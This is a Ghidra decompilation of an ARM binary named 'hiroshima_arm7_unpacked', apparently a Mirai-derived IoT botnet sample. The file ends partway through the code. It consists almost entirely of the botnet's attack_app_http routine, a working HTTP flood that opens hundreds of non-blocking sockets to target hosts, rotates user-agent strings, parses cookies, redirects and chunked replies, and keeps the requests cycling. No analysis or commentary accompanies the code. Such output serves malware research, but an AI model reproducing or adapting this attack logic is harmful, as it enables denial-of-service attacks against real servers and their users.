/*
 * Decompilato con Ghidra 11.4.3
 * Programma: hiroshima_arm7_unpacked
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// ---- _init @ 000080d4 ----

int _init(EVP_PKEY_CTX *ctx)

{
  return (int)ctx;
}

// ---- __do_global_dtors_aux @ 000080f0 ----

void __do_global_dtors_aux(void)

{
  char *pcVar1;
  
  pcVar1 = DAT_00008128;
  if (*DAT_00008128 == '\0') {
    if (DAT_0000812c != (code *)0x0) {
      (*DAT_0000812c)(DAT_00008130);
    }
    *pcVar1 = '\x01';
  }
  return;
}

// ---- frame_dummy @ 00008134 ----

void frame_dummy(void)

{
  if (DAT_00008180 != (code *)0x0) {
    (*DAT_00008180)(DAT_00008184,DAT_00008188);
  }
  if ((*DAT_0000818c != 0) && (DAT_00008190 != (code *)0x0)) {
    (*DAT_00008190)();
  }
  return;
}

// ---- _start @ 00008194 ----

void processEntry _start(undefined4 param_1,undefined4 param_2)

{
  __uClibc_main(DAT_000081c8,param_2,&stack0x00000004,DAT_000081cc,DAT_000081c4,param_1);
  return;
}

// ---- attack_app_http @ 000081d0 ----
void attack_app_http(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  size_t __nmemb;
  uint uVar7;
  int iVar8;
  undefined4 *puVar9;
  undefined4 uVar10;
  uint uVar11;
  time_t tVar12;
  size_t __n;
  undefined4 uVar13;
  int *piVar14;
  ssize_t sVar15;
  byte *__s;
  int extraout_r1;
  undefined1 *puVar16;
  uint uVar17;
  undefined4 *puVar18;
  byte *pbVar19;
  byte *pbVar20;
  int *piVar21;
  size_t sVar22;
  undefined4 *puVar23;
  bool bVar24;
  uint local_518c;
  undefined1 *local_5184;
  int *local_517c;
  size_t local_5154;
  byte abStack_514e [10242];
  undefined1 auStack_294c [10240];
  fd_set local_14c;
  fd_set local_cc;
  sockaddr local_4c;
  timeval local_3c;
  socklen_t local_34;
  int local_30;
  int local_2c;
  undefined1 auStack_28 [4];
  
  iVar3 = attack_get_opt_str(param_3,param_4,0x15,0);
  iVar4 = attack_get_opt_str(param_3,param_4,0x14,DAT_00009044);
  iVar5 = attack_get_opt_str(param_3,param_4,8,0);
  iVar6 = attack_get_opt_str(param_3,param_4,0x16,DAT_00009010);
  __nmemb = attack_get_opt_int(param_3,param_4,0x18,1);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0x50);
  __s = abStack_514e + 1;
  memset(__s,0,0x2801);
  if ((((iVar6 == 0 || iVar5 == 0) || (iVar8 = util_strlen(iVar6), 0xff < iVar8)) ||
      (iVar8 = util_strlen(iVar5), 0x7f < iVar8)) || (iVar8 = util_strlen(iVar4), 9 < iVar8)) {
    return;
  }
  local_2c = 0;
  while (iVar8 = util_strlen(iVar4), local_2c < iVar8) {
    if (*(byte *)(iVar4 + local_2c) - 0x61 < 0x1a) {
      *(byte *)(iVar4 + local_2c) = *(byte *)(iVar4 + local_2c) - 0x20;
    }
    local_2c = local_2c + 1;
  }
  table_unlock_val(0x31);
  table_unlock_val(0x32);
  table_unlock_val(0x33);
  table_unlock_val(0x34);
  table_unlock_val(0x35);
  table_unlock_val(0x36);
  table_unlock_val(0x37);
  table_unlock_val(0x38);
  table_unlock_val(0x39);
  table_unlock_val(0x3a);
  if (499 < (int)__nmemb) {
    __nmemb = 500;
  }
  table_unlock_val(0x3b);
  puVar9 = (undefined4 *)calloc(__nmemb,0xc44);
  if (0 < (int)__nmemb) {
    sVar22 = 0;
    puVar18 = puVar9;
    do {
      *puVar18 = 0xffffffff;
      *(undefined1 *)(puVar18 + 1) = 0;
      __aeabi_idivmod(sVar22,param_1);
      iVar8 = extraout_r1 * 0x18 + param_2;
      puVar23 = puVar18 + 0x85;
      puVar18[4] = *(undefined4 *)(iVar8 + 0x10);
      util_strcpy(puVar23,iVar6);
      if (*(char *)(puVar18 + 0x85) != '/') {
        uVar10 = util_strlen(puVar23);
        memmove((int)puVar18 + 0x215,puVar23,uVar10);
        *(undefined1 *)(puVar18 + 0x85) = 0x2f;
      }
      util_strcpy(puVar18 + 0x168,iVar4);
      util_strcpy((int)puVar18 + 0x597,iVar4);
      util_strcpy((int)puVar18 + 0x315,iVar5);
      if (*(byte *)(iVar8 + 0x14) < 0x20) {
        uVar17 = *(uint *)(iVar8 + 0x10);
        uVar11 = rand_next();
        uVar11 = (uVar17 >> 0x18 | (uVar17 & 0xff0000) >> 8 | (uVar17 & 0xff00) << 8 |
                 uVar17 << 0x18) + (uVar11 >> *(sbyte *)(iVar8 + 0x14));
        puVar18[4] = uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 |
                     uVar11 * 0x1000000;
      }
      uVar11 = rand_next();
      uVar10 = (undefined4)((ulonglong)uVar11 * (ulonglong)DAT_00009014);
      switch(uVar11 + (uint)((ulonglong)uVar11 * (ulonglong)DAT_00009014 >> 0x23) * -0xf) {
      case 0:
        table_unlock_val(0x3c,uVar10);
        uVar10 = table_retrieve_val(0x3c,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x3c);
        break;
      case 1:
        table_unlock_val(0x3d,uVar10);
        uVar10 = table_retrieve_val(0x3d,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x3d);
        break;
      case 2:
        table_unlock_val(0x3e,uVar10);
        uVar10 = table_retrieve_val(0x3e,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x3e);
        break;
      case 3:
        table_unlock_val(0x3f,uVar10);
        uVar10 = table_retrieve_val(0x3f,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x3f);
        break;
      case 4:
        table_unlock_val(0x40,uVar10);
        uVar10 = table_retrieve_val(0x40,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x40);
        break;
      case 5:
        table_unlock_val(0x41,uVar10);
        uVar10 = table_retrieve_val(0x41,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x41);
        break;
      case 6:
        table_unlock_val(0x42,uVar10);
        uVar10 = table_retrieve_val(0x42,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x42);
        break;
      case 7:
        table_unlock_val(0x43,uVar10);
        uVar10 = table_retrieve_val(0x43,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x43);
        break;
      case 8:
        table_unlock_val(0x44,uVar10);
        uVar10 = table_retrieve_val(0x44,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x44);
        break;
      case 9:
        table_unlock_val(0x45,uVar10);
        uVar10 = table_retrieve_val(0x45,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x45);
        break;
      case 10:
        table_unlock_val(0x46,uVar10);
        uVar10 = table_retrieve_val(0x46,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x46);
        break;
      case 0xb:
        table_unlock_val(0x47,uVar10);
        uVar10 = table_retrieve_val(0x47,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x47);
        break;
      case 0xc:
        table_unlock_val(0x48,uVar10);
        uVar10 = table_retrieve_val(0x48,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x48);
        break;
      case 0xd:
        table_unlock_val(0x49,uVar10);
        uVar10 = table_retrieve_val(0x49,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x49);
        break;
      case 0xe:
        table_unlock_val(0x4a,uVar10);
        uVar10 = table_retrieve_val(0x4a,0);
        util_strcpy(puVar18 + 5,uVar10);
        table_lock_val(0x4a);
      }
      util_strcpy(puVar23,iVar6);
      sVar22 = sVar22 + 1;
      puVar18 = puVar18 + 0x311;
    } while (sVar22 != __nmemb);
  }
LAB_00008554:
  do {
    do {
      do {
        local_517c = puVar9 + 0x16b;
        local_5184 = auStack_294c;
        local_518c = uVar7 & 0xff;
        tVar12 = time((time_t *)0x0);
        local_cc.fds_bits[0] = 0;
        iVar4 = 4;
        do {
          iVar5 = iVar4;
          *(undefined4 *)((int)local_cc.fds_bits + iVar5) = 0;
          iVar4 = iVar5 + 4;
        } while (iVar5 + 4 != 0x80);
        local_14c.fds_bits[0] = 0;
        iVar4 = iVar5 + -0x78;
        do {
          iVar5 = iVar4 + 4;
          *(undefined4 *)((int)local_14c.fds_bits + iVar4) = 0;
          iVar4 = iVar5;
        } while (iVar5 != 0x80);
      } while ((int)__nmemb < 1);
      iVar4 = 0;
      sVar22 = 0;
      piVar14 = local_517c;
      do {
        while (cVar1 = (char)piVar14[-0x16a], cVar1 == '\x01') {
          iVar5 = piVar14[1];
          bVar24 = iVar5 != 0;
          if (bVar24) {
            iVar5 = 4;
          }
          if (bVar24) {
            *(char *)(piVar14 + -0x16a) = (char)iVar5;
LAB_000088e4:
            piVar14[3] = -1;
            *piVar14 = 0;
            util_zero(piVar14 + 0xa6,0x400);
            piVar14[0xa5] = 0;
            util_zero(local_5184,0x2800);
            iVar5 = util_strlen(local_5184);
            iVar6 = (int)piVar14 + -0x15;
            util_strcpy(local_5184 + iVar5,iVar6);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009018);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,piVar14 + -0xe6);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_0000901c);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,piVar14 + -0x166);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009020);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,(int)piVar14 + -0x297);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009030);
            table_unlock_val(0x2d);
            iVar5 = util_strlen(local_5184);
            uVar10 = table_retrieve_val(0x2d,0);
            util_strcpy(local_5184 + iVar5,uVar10);
            table_lock_val(0x2d);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009030);
            table_unlock_val(0x2e);
            iVar5 = util_strlen(local_5184);
            uVar10 = table_retrieve_val(0x2e,0);
            util_strcpy(local_5184 + iVar5,uVar10);
            table_lock_val(0x2e);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009030);
            table_unlock_val(0x2f);
            iVar5 = util_strlen(local_5184);
            uVar10 = table_retrieve_val(0x2f,0);
            util_strcpy(local_5184 + iVar5,uVar10);
            table_lock_val(0x2f);
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009030);
            if (iVar3 != 0) {
              table_unlock_val(0x30);
              iVar5 = util_strlen(local_5184);
              uVar10 = table_retrieve_val(0x30,0);
              util_strcpy(local_5184 + iVar5,uVar10);
              table_lock_val(0x30);
              iVar5 = util_strlen(local_5184);
              util_strcpy(local_5184 + iVar5,DAT_00009030);
              iVar5 = util_strlen(local_5184);
              uVar10 = table_retrieve_val(0x35,0);
              util_strcpy(local_5184 + iVar5,uVar10);
              iVar5 = util_strlen(local_5184);
              util_strcpy(local_5184 + iVar5,DAT_00009018);
              uVar10 = util_strlen(iVar3);
              iVar5 = util_strlen(local_5184);
              util_itoa(uVar10,10,local_5184 + iVar5);
              iVar5 = util_strlen(local_5184);
              util_strcpy(local_5184 + iVar5,DAT_00009030);
            }
            if (0 < piVar14[4]) {
              iVar5 = util_strlen(local_5184);
              util_strcpy(local_5184 + iVar5,DAT_00009024);
              local_2c = 0;
              if (0 < piVar14[4]) {
                do {
                  iVar5 = util_strlen(local_5184);
                  util_strcpy(local_5184 + iVar5,piVar14 + local_2c * 0x20 + 5);
                  iVar5 = util_strlen(local_5184);
                  util_strcpy(local_5184 + iVar5,DAT_00009028);
                  local_2c = local_2c + 1;
                } while (local_2c < piVar14[4]);
              }
              iVar5 = util_strlen(local_5184);
              util_strcpy(local_5184 + iVar5,DAT_00009030);
            }
            iVar5 = util_strlen(local_5184);
            util_strcpy(local_5184 + iVar5,DAT_00009030);
            if (iVar3 != 0) {
              iVar5 = util_strlen(local_5184);
              util_strcpy(local_5184 + iVar5,iVar3);
            }
            iVar5 = util_strcmp(iVar6,piVar14 + -3);
            if (iVar5 == 0) {
              util_strcpy(iVar6,piVar14 + -3);
            }
            iVar5 = piVar14[-0x16b];
            __n = util_strlen(local_5184);
            send(iVar5,local_5184,__n,0x4000);
            uVar11 = piVar14[-0x16b];
            local_cc.fds_bits[uVar11 >> 5] = local_cc.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
            *(undefined1 *)(piVar14 + -0x16a) = 6;
            if (iVar4 < (int)uVar11) {
              iVar4 = uVar11 + 1;
            }
            piVar14[-0x168] = tVar12;
            goto LAB_0000861c;
          }
          *(char *)(piVar14 + -0x16a) = (char)iVar5;
LAB_00008650:
          local_4c.sa_family = 0;
          local_4c.sa_data[0] = '\0';
          local_4c.sa_data[1] = '\0';
          local_4c.sa_data[2] = '\0';
          local_4c.sa_data[3] = '\0';
          local_4c.sa_data[4] = '\0';
          local_4c.sa_data[5] = '\0';
          local_4c.sa_data[6] = '\0';
          local_4c.sa_data[7] = '\0';
          local_4c.sa_data[8] = '\0';
          local_4c.sa_data[9] = '\0';
          local_4c.sa_data[10] = '\0';
          local_4c.sa_data[0xb] = '\0';
          local_4c.sa_data[0xc] = '\0';
          local_4c.sa_data[0xd] = '\0';
          if (piVar14[-0x16b] != -1) {
            close(piVar14[-0x16b]);
          }
          iVar5 = socket(2,1,0);
          piVar14[-0x16b] = iVar5;
          if (iVar5 != -1) {
            uVar11 = fcntl(iVar5,3,0);
            fcntl(iVar5,4,uVar11 | 0x800);
            local_2c = 0xffff;
            setsockopt(piVar14[-0x16b],0,8,&local_2c,4);
            local_4c.sa_data._2_4_ = piVar14[-0x167];
            *(undefined1 *)(piVar14 + -0x16a) = 2;
            local_4c.sa_data._0_2_ = (ushort)(uVar7 >> 8) & 0xff | (ushort)(local_518c << 8);
            local_4c.sa_family = 2;
            piVar14[-0x169] = tVar12;
            connect(piVar14[-0x16b],&local_4c,0x10);
            uVar11 = piVar14[-0x16b];
            puVar16 = auStack_28 + (uVar11 >> 5) * 4;
LAB_00008740:
            *(uint *)(puVar16 + -0x124) = *(uint *)(puVar16 + -0x124) | 1 << (uVar11 & 0x1f);
            if (iVar4 < (int)uVar11) {
              iVar4 = uVar11 + 1;
              goto LAB_00008760;
            }
          }
LAB_0000861c:
          sVar22 = sVar22 + 1;
          piVar14 = piVar14 + 0x311;
          if (sVar22 == __nmemb) goto LAB_00008778;
        }
        if (cVar1 == '\0') goto LAB_00008650;
        if (cVar1 == '\x02') {
          if (0x1e < (uint)(tVar12 - piVar14[-0x169])) {
LAB_00008604:
            *(undefined1 *)(piVar14 + -0x16a) = 0;
            close(piVar14[-0x16b]);
            piVar14[-0x16b] = -1;
            goto LAB_0000861c;
          }
          uVar11 = piVar14[-0x16b];
          puVar16 = auStack_28 + (uVar11 >> 5) * 4;
          goto LAB_00008740;
        }
        if (cVar1 == '\x04') goto LAB_000088e4;
        if (cVar1 != '\x06') {
          if (cVar1 == '\a') {
            uVar11 = piVar14[-0x16b];
            local_cc.fds_bits[uVar11 >> 5] = local_cc.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
            if (iVar4 < (int)uVar11) {
              iVar4 = uVar11 + 1;
              goto LAB_00008760;
            }
          }
          else if (cVar1 == '\n') {
            uVar11 = piVar14[-0x16b];
            local_cc.fds_bits[uVar11 >> 5] = local_cc.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
            if (iVar4 < (int)uVar11) {
              iVar4 = uVar11 + 1;
              goto LAB_00008760;
            }
          }
          else {
            if (cVar1 != '\v') goto LAB_00008604;
            *(undefined1 *)(piVar14 + -0x16a) = 0;
            close(piVar14[-0x16b]);
            piVar14[-0x16b] = -1;
          }
          goto LAB_0000861c;
        }
        uVar11 = piVar14[-0x16b];
        local_cc.fds_bits[uVar11 >> 5] = local_cc.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
        if ((int)uVar11 <= iVar4) goto LAB_0000861c;
        iVar4 = uVar11 + 1;
LAB_00008760:
        sVar22 = sVar22 + 1;
        piVar14 = piVar14 + 0x311;
      } while (sVar22 != __nmemb);
LAB_00008778:
    } while (iVar4 == 0);
    local_3c.tv_sec = 1;
    local_3c.tv_usec = 0;
    iVar4 = select(iVar4,&local_cc,&local_14c,(fd_set *)0x0,&local_3c);
    tVar12 = time((time_t *)0x0);
  } while (iVar4 < 1);
  local_5154 = 0;
LAB_00008834:
  uVar11 = local_517c[-0x16b];
  if (uVar11 != 0xffffffff) {
    iVar4 = (uVar11 >> 5) * 4;
    uVar17 = uVar11 & 0x1f;
    if ((local_14c.fds_bits[uVar11 >> 5] >> uVar17 & 1U) != 0) {
      local_30 = 0;
      local_34 = 4;
      iVar4 = getsockopt(uVar11,1,4,&local_30,&local_34);
      if (iVar4 != 0 || local_30 != 0) {
        close(local_517c[-0x16b]);
        local_517c[-0x16b] = -1;
        *(undefined1 *)(local_517c + -0x16a) = 0;
        goto LAB_00008814;
      }
      uVar17 = local_517c[-0x16b] & 0x1f;
      iVar4 = ((uint)local_517c[-0x16b] >> 5) << 2;
      *(undefined1 *)(local_517c + -0x16a) = 4;
    }
    if ((*(int *)((int)local_cc.fds_bits + iVar4) >> uVar17 & 1U) == 0) goto LAB_00008814;
    cVar1 = (char)local_517c[-0x16a];
    if (cVar1 == '\x06') {
      util_zero(__s,0x2800);
      sVar15 = recv(local_517c[-0x16b],__s,0x2800,0x4002);
      if (sVar15 < 1) {
LAB_00009578:
        close(local_517c[-0x16b]);
        local_517c[-0x16b] = -1;
        *(undefined1 *)(local_517c + -0x16a) = 0;
      }
      else {
        iVar4 = util_memsearch(__s,sVar15,DAT_0000903c,4);
        if ((iVar4 != -1) || (0x27ff < sVar15)) {
          iVar4 = util_memsearch(__s,sVar15,DAT_0000903c,4);
          __s[iVar4] = 0;
          uVar10 = table_retrieve_val(0x3b,0);
          iVar4 = util_stristr(__s,sVar15,uVar10);
          if (iVar4 != -1) {
            *local_517c = 2;
          }
          uVar10 = table_retrieve_val(0x3a,0);
          iVar4 = util_stristr(__s,sVar15,uVar10);
          if (iVar4 != -1) {
            *local_517c = 1;
          }
          local_517c[1] = 0;
          uVar10 = table_retrieve_val(0x39,0);
          iVar4 = util_stristr(__s,sVar15,uVar10);
          if (iVar4 != -1) {
            uVar10 = table_retrieve_val(0x39,0);
            iVar4 = util_stristr(__s,sVar15,uVar10);
            if (__s[iVar4] == 0x20) {
              iVar4 = iVar4 + 1;
            }
            pbVar20 = __s + iVar4;
            iVar5 = util_memsearch(pbVar20,sVar15 - iVar4,DAT_00009030,2);
            if (iVar5 != -1) {
              if (1 < iVar5) {
                iVar5 = iVar5 + -2;
              }
              abStack_514e[iVar4 + iVar5 + 1] = 0;
              uVar10 = util_strlen(pbVar20);
              uVar13 = table_retrieve_val(0x38,0);
              iVar4 = util_stristr(pbVar20,uVar10,uVar13);
              if (iVar4 != 0) {
                local_517c[1] = 1;
              }
            }
          }
          local_517c[2] = 0;
          uVar10 = table_retrieve_val(0x36,0);
          iVar4 = util_stristr(__s,sVar15,uVar10);
          if (iVar4 != -1) {
            uVar10 = table_retrieve_val(0x36,0);
            iVar4 = util_stristr(__s,sVar15,uVar10);
            if (__s[iVar4] == 0x20) {
              iVar4 = iVar4 + 1;
            }
            pbVar20 = __s + iVar4;
            iVar5 = util_memsearch(pbVar20,sVar15 - iVar4,DAT_00009030,2);
            if (iVar5 != -1) {
              if (1 < iVar5) {
                iVar5 = iVar5 + -2;
              }
              abStack_514e[iVar4 + iVar5 + 1] = 0;
              uVar10 = util_strlen(pbVar20);
              uVar13 = table_retrieve_val(0x37,0);
              iVar4 = util_stristr(pbVar20,uVar10,uVar13);
              if (iVar4 != 0) {
                local_517c[2] = 1;
              }
            }
          }
          uVar10 = table_retrieve_val(0x35,0);
          iVar4 = util_stristr(__s,sVar15,uVar10);
          if (iVar4 == -1) {
            local_517c[3] = 0;
          }
          else {
            uVar10 = table_retrieve_val(0x35,0);
            iVar4 = util_stristr(__s,sVar15,uVar10);
            if (__s[iVar4] == 0x20) {
              iVar4 = iVar4 + 1;
            }
            iVar5 = util_memsearch(__s + iVar4,sVar15 - iVar4,DAT_00009030,2);
            if (iVar5 != -1) {
              if (1 < iVar5) {
                iVar5 = iVar5 + -2;
              }
              abStack_514e[iVar4 + iVar5 + 1] = 0;
              iVar4 = util_atoi(__s + iVar4,10);
              local_517c[3] = iVar4;
            }
          }
          iVar4 = 0;
LAB_00009378:
          do {
            pbVar20 = __s + iVar4;
            uVar10 = table_retrieve_val(0x34,0);
            iVar5 = util_stristr(pbVar20,sVar15,uVar10);
            if ((iVar5 == -1) || (4 < local_517c[4])) goto LAB_000095b0;
            uVar10 = table_retrieve_val(0x34,0);
            iVar6 = util_stristr(pbVar20,sVar15,uVar10);
            iVar5 = iVar6 + iVar4;
            if (__s[iVar5] == 0x20) {
              iVar6 = iVar6 + 1;
            }
            iVar8 = (sVar15 - iVar4) - iVar6;
            pbVar20 = pbVar20 + iVar6;
            if (__s[iVar5] == 0x20) {
              iVar5 = iVar6 + iVar4;
            }
            iVar4 = iVar5;
            iVar5 = util_memsearch(pbVar20,iVar8,DAT_00009030,2);
            if (iVar5 != -1) {
              if (1 < iVar5) {
                iVar5 = iVar5 + -2;
              }
              pbVar19 = __s + iVar4;
              iVar6 = util_memsearch(pbVar20,iVar8,DAT_0000902c,1);
              if (0 < iVar6) {
                iVar5 = util_memsearch(pbVar20,iVar8,DAT_0000902c,1);
                iVar5 = iVar5 + -1;
              }
              abStack_514e[iVar4 + iVar5 + 1] = 0;
              local_2c = 0;
              do {
                iVar6 = util_strlen(pbVar19);
                iVar5 = local_2c;
                if (iVar6 <= local_2c) {
                  if (pbVar19[local_2c] != 0x3d) goto LAB_00009378;
                  break;
                }
                pbVar20 = pbVar19 + local_2c;
                local_2c = local_2c + 1;
              } while (*pbVar20 != 0x3d);
              local_2c = 0;
              if (0 < local_517c[4]) {
                do {
                  iVar6 = util_strncmp(pbVar19,local_517c + local_2c * 0x20 + 5,iVar5);
                  if (iVar6 != 0) goto LAB_00009378;
                  local_2c = local_2c + 1;
                } while (local_2c < local_517c[4]);
              }
              iVar5 = util_strlen(pbVar19);
              if (iVar5 < 0x80) {
                util_strcpy(local_517c + local_517c[4] * 0x20 + 5,pbVar19);
                local_517c[4] = local_517c[4] + 1;
              }
            }
          } while( true );
        }
      }
      goto LAB_00008814;
    }
    if (cVar1 == '\a') {
      piVar14 = __GI___errno_location();
      iVar4 = local_517c[0xa5];
      piVar21 = local_517c + 0xa6;
      while( true ) {
        if (iVar4 == 0x400) {
          memmove(piVar21,local_517c + 0xb6,0x3c0);
          local_517c[0xa5] = local_517c[0xa5] + -0x40;
        }
        *piVar14 = 0;
        sVar15 = recv(local_517c[-0x16b],(void *)((int)piVar21 + local_517c[0xa5]),
                      0x400 - local_517c[0xa5],0x4000);
        if (sVar15 == 0) break;
        if (sVar15 == -1) {
          if (*piVar14 != 0xb) {
            close(local_517c[-0x16b]);
            local_517c[-0x16b] = -1;
            *(undefined1 *)(local_517c + -0x16a) = 0;
          }
          goto LAB_00008814;
        }
        iVar4 = local_517c[0xa5] + sVar15;
        local_517c[0xa5] = iVar4;
        local_517c[-0x169] = tVar12;
        do {
          iVar5 = local_517c[3];
          if (iVar5 < 1) {
            iVar6 = 0;
          }
          else {
            iVar6 = iVar5;
            if (iVar4 <= iVar5) {
              iVar6 = iVar4;
            }
            iVar5 = iVar5 - iVar6;
            local_517c[3] = iVar5;
            if (*local_517c == 1) {
              uVar10 = table_retrieve_val(0x31,0);
              iVar4 = util_memsearch(piVar21,iVar4,uVar10,0xb);
              if (iVar4 != -1) {
                iVar4 = local_517c[0xa5];
                uVar10 = table_retrieve_val(0x31,0);
                iVar4 = util_memsearch(piVar21,iVar4,uVar10,0xb);
                iVar8 = (int)piVar21 + iVar4;
                iVar5 = util_memsearch(iVar8,local_517c[0xa5] - iVar4,DAT_0000904c,1);
                iVar6 = local_517c[4];
                iVar5 = iVar5 + iVar4;
                *(undefined1 *)((int)local_517c + iVar5 + 0x297) = 0;
                if ((iVar6 < 5) && (iVar4 = util_strlen(iVar8), iVar4 < 0x80)) {
                  util_strcpy(local_517c + local_517c[4] * 0x20 + 5,iVar8);
                  iVar6 = local_517c[4];
                  iVar4 = util_strlen(local_517c + iVar6 * 0x20 + 5);
                  util_strcpy((int)(local_517c + iVar6 * 0x20 + 5) + iVar4,DAT_00009048);
                  iVar8 = (int)piVar21 + iVar5 + 3;
                  iVar4 = util_memsearch(iVar8,local_517c[0xa5] - (iVar5 + 3),DAT_0000904c,1);
                  iVar6 = local_517c[4];
                  *(undefined1 *)((int)local_517c + iVar4 + iVar5 + 0x29a) = 0;
                  iVar4 = util_strlen(local_517c + iVar6 * 0x20 + 5);
                  util_strcpy((int)(local_517c + iVar6 * 0x20 + 5) + iVar4,iVar8);
                  local_517c[4] = local_517c[4] + 1;
                }
                local_517c[3] = -1;
                *(undefined1 *)(local_517c + -0x16a) = 10;
                goto LAB_00008814;
              }
              iVar5 = local_517c[3];
            }
          }
          if (iVar5 == 0) {
            if (local_517c[2] == 1) {
              iVar4 = util_memsearch(piVar21,local_517c[0xa5],DAT_00009030,2);
              if (iVar4 != -1) {
                iVar6 = util_memsearch(piVar21,local_517c[0xa5],DAT_00009030,2);
                uVar10 = DAT_0000902c;
                *(undefined1 *)((int)local_517c + iVar6 + 0x296) = 0;
                iVar4 = util_memsearch(piVar21,iVar6,uVar10,1);
                if (iVar4 != -1) {
                  iVar4 = util_memsearch(piVar21,iVar6,DAT_0000902c,1);
                  *(undefined1 *)((int)local_517c + iVar4 + 0x298) = 0;
                }
                iVar4 = util_atoi(piVar21,0x10);
                if (iVar4 == 0) {
                  *(undefined1 *)(local_517c + -0x16a) = 1;
                  goto LAB_00008814;
                }
                local_517c[3] = iVar4 + 2;
              }
            }
            else {
              local_517c[3] = local_517c[0xa5] - iVar6;
              if (local_517c[0xa5] - iVar6 == 0) {
                *(undefined1 *)(local_517c + -0x16a) = 1;
                goto LAB_00008814;
              }
            }
          }
          if (iVar6 == 0) break;
          iVar4 = local_517c[0xa5];
          local_517c[0xa5] = iVar4 - iVar6;
          memmove(piVar21,(int)piVar21 + iVar6,iVar4 - iVar6);
          iVar4 = local_517c[0xa5];
          *(undefined1 *)((int)local_517c + iVar4 + 0x298) = 0;
        } while (iVar4 != 0);
        if ((char)local_517c[-0x16a] != '\a') goto LAB_00008814;
        iVar4 = local_517c[0xa5];
      }
      *piVar14 = 0x68;
      close(local_517c[-0x16b]);
      local_517c[-0x16b] = -1;
      *(undefined1 *)(local_517c + -0x16a) = 0;
      goto LAB_00008814;
    }
    if (cVar1 != '\n') goto LAB_00008814;
    piVar14 = __GI___errno_location();
    do {
      *piVar14 = 0;
      sVar15 = recv(local_517c[-0x16b],__s,0x2800,0x4000);
      if (sVar15 == 0) {
        *piVar14 = 0x68;
        goto LAB_00009578;
      }
    } while (sVar15 != -1);
    if (*piVar14 != 0xb) goto LAB_00009578;
    if ((char)local_517c[-0x16a] == '\0') goto LAB_00008814;
    goto LAB_0000967c;
  }
  goto LAB_00008814;
LAB_000095b0:
  uVar10 = table_retrieve_val(0x33,0);
  iVar4 = util_stristr(__s,sVar15,uVar10);
  if (iVar4 != -1) {
    uVar10 = table_retrieve_val(0x33,0);
    iVar4 = util_stristr(__s,sVar15,uVar10);
    if (__s[iVar4] == 0x20) {
      iVar4 = iVar4 + 1;
    }
    pbVar20 = __s + iVar4;
    iVar5 = util_memsearch(pbVar20,sVar15 - iVar4,DAT_00009030,2);
    if (iVar5 != -1) {
      if (1 < iVar5) {
        iVar5 = iVar5 + -2;
      }
      abStack_514e[iVar4 + iVar5 + 1] = 0;
      iVar6 = util_memsearch(pbVar20,iVar5 + 1,DAT_00009038,4);
      if (iVar6 == 4) {
        local_2c = 7;
        if (abStack_514e[iVar4 + 5] == 0x73) {
          local_2c = 8;
        }
        memmove(pbVar20,pbVar20 + local_2c,(iVar5 + 1) - local_2c);
        local_2c = 0;
        bVar2 = __s[iVar4];
        pbVar19 = pbVar20;
        while (bVar2 != 0) {
          if (bVar2 == 0x2f) {
            *pbVar19 = 0;
            break;
          }
          local_2c = local_2c + 1;
          pbVar19 = pbVar20 + local_2c;
          bVar2 = pbVar20[local_2c];
        }
        iVar5 = util_strlen(pbVar20);
        if ((0 < iVar5) && (iVar5 = util_strlen(pbVar20), iVar5 < 0x80)) {
          util_strcpy((int)local_517c + -0x297,pbVar20);
        }
        iVar5 = util_strlen(abStack_514e + local_2c + iVar4 + 2);
        if (iVar5 < 0x100) {
          util_zero((int)local_517c + -0x397,0xff);
          iVar5 = util_strlen(abStack_514e + local_2c + iVar4 + 2);
          if (0 < iVar5) {
            util_strcpy((int)local_517c + -0x397,abStack_514e + local_2c + iVar4 + 2);
          }
        }
      }
      else if (__s[iVar4] == 0x2f) {
        util_zero((int)local_517c + -0x397,0xff);
        iVar5 = util_strlen(abStack_514e + local_2c + iVar4 + 2);
        if ((0 < iVar5) && (iVar5 = util_strlen(abStack_514e + local_2c + iVar4 + 2), iVar5 < 0x100)
           ) {
          util_strcpy((int)local_517c + -0x397,abStack_514e + local_2c + iVar4 + 2);
        }
      }
LAB_0000967c:
      *(undefined1 *)(local_517c + -0x16a) = 1;
      goto LAB_00008814;
    }
  }
  uVar10 = table_retrieve_val(0x32,0);
  iVar4 = util_stristr(__s,sVar15,uVar10);
